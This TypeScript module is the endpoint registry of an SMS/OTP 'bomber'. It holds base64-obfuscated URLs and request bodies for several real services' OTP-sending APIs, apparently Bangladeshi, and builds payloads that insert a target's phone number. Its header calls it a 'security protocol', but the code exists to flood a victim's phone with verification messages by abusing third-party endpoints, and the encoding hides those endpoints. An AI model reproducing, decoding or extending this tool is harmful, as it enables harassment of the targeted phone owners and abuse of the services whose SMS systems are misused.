
/**
 * SECURITY PROTOCOL V4.2 - ENI BOMBER OBSTRUCTION LAYER
 * This module obfuscates sensitive vector URLs and payloads.
 * Decoded names are user-friendly for UI display.
 */

const decode = (str: string) => atob(str);

// Obfuscated database of vectors with friendly names
const SECURE_REGISTRY = [
  { n: 'VWx0cmFuZXQgVmVjdG9y', u: 'aHR0cHM6Ly91bHRyYW5ldHJuLmNvbS5ici9mb250cy9hcGkucGhwP251bWJlcj0=', m: 'GET' },
  { n: 'Qmlrcm95IEVuZ2luZQ==', u: 'aHR0cHM6Ly9iaWtyb3kuY29tL2RhdGEvcGhvbmVfbnVtYmVyX2xvZ2luL3ZlcmlmaWNhdGlvbnMvcGhvbmVfbG9naW4/cGhvbmU9', m: 'GET' },
  { n: 'RUNvdXJpZXIgUHVsc2U=', u: 'aHR0cHM6Ly9iYWNrb2ZmaWNlLmVjb3VyaWVyLmNvbS5iZC9hcGkvd2ViL2luZGl2aWR1YWwtc2VuZC1vdHA/bW9iaWxlPQ==', m: 'GET' },
  { n: 'U2hpa2hvIEF1dGg=', u: 'aHR0cHM6Ly9hcGkuc2hpa2hvLmNvbS9hdXRoL3YyL3NlbmQvc21z', m: 'POST', p: 'eyJhdXRoX3R5cGUiOiJsb2dpbiIsInZlbmRvciI6InNoaWtobyIsInR5cGUiOiJzdHVkZW50In0=' },
  { n: 'RW9uQmF6YXIgQ29yZQ==', u: 'aHR0cHM6Ly9hcHAuZW9uYmF6YXIuY29tL2FwaS9hdXRoL2xvZ2lu', m: 'POST', p: 'eyJtZXRob2QiOiJvdHAifQ==' },
  { n: 'TmVzY28gR2F0ZXdheQ==', u: 'aHR0cHM6Ly9uZXNjby5zc2x3aXJlbGVzcy5jb20vYXBpL3YxL2xvZ2lu', m: 'POST', p: 'e30=' },
  { n: 'UXVpekdpcmkgVjI=', u: 'aHR0cHM6Ly9kZXZlbG9wZXIucXVpemdpcmkueHl6L2FwaS92Mi4wL3NlbmQtb3Rw', m: 'POST', p: 'eyJjb3VudHJ5X2NvZGUiOiIrODgwIn0=' },
  { n: 'SG9pY2hvaSBUViBEZWx0YQ==', u: 'aHR0cHM6Ly9wcm9kLWFwaS52aWV3bGlmdC5jb20vaWRlbnRpdHkvc2lnbnVwP3NpdGU9aG9pY2hvaXR2', m: 'POST', p: 'eyJyZXF1ZXN0VHlwZSI6InNlbmQiLCJlbWFpbENvbnNlbnQiOnRydWUsIndoYXRzYXBwQ29uc2VudCI6dHJ1ZX0=' }
];

export interface DecodedVector {
  name: string;
  url: string;
  method: string;
  getPayload: (target: string) => any;
}

export const getSecureVectors = (): DecodedVector[] => {
  return SECURE_REGISTRY.map(v => {
    const name = decode(v.n);
    return {
      name,
      url: decode(v.u),
      method: v.m as 'GET' | 'POST',
      getPayload: (target: string) => {
        if (!v.p && v.m === 'GET') return null;
        const base = v.p ? JSON.parse(decode(v.p)) : {};
        // Mapping friendly names to their specific payload requirements
        if (name === 'Shikho Auth') return { ...base, phone: target };
        if (name === 'EonBazar Core') return { ...base, mobile: target };
        if (name === 'Nesco Gateway') return { phone_number: target };
        if (name === 'QuizGiri V2') return { ...base, phone: target };
        if (name === 'Hoichoi TV Delta') return { ...base, phoneNumber: target };
        return base;
      }
    };
  });
};
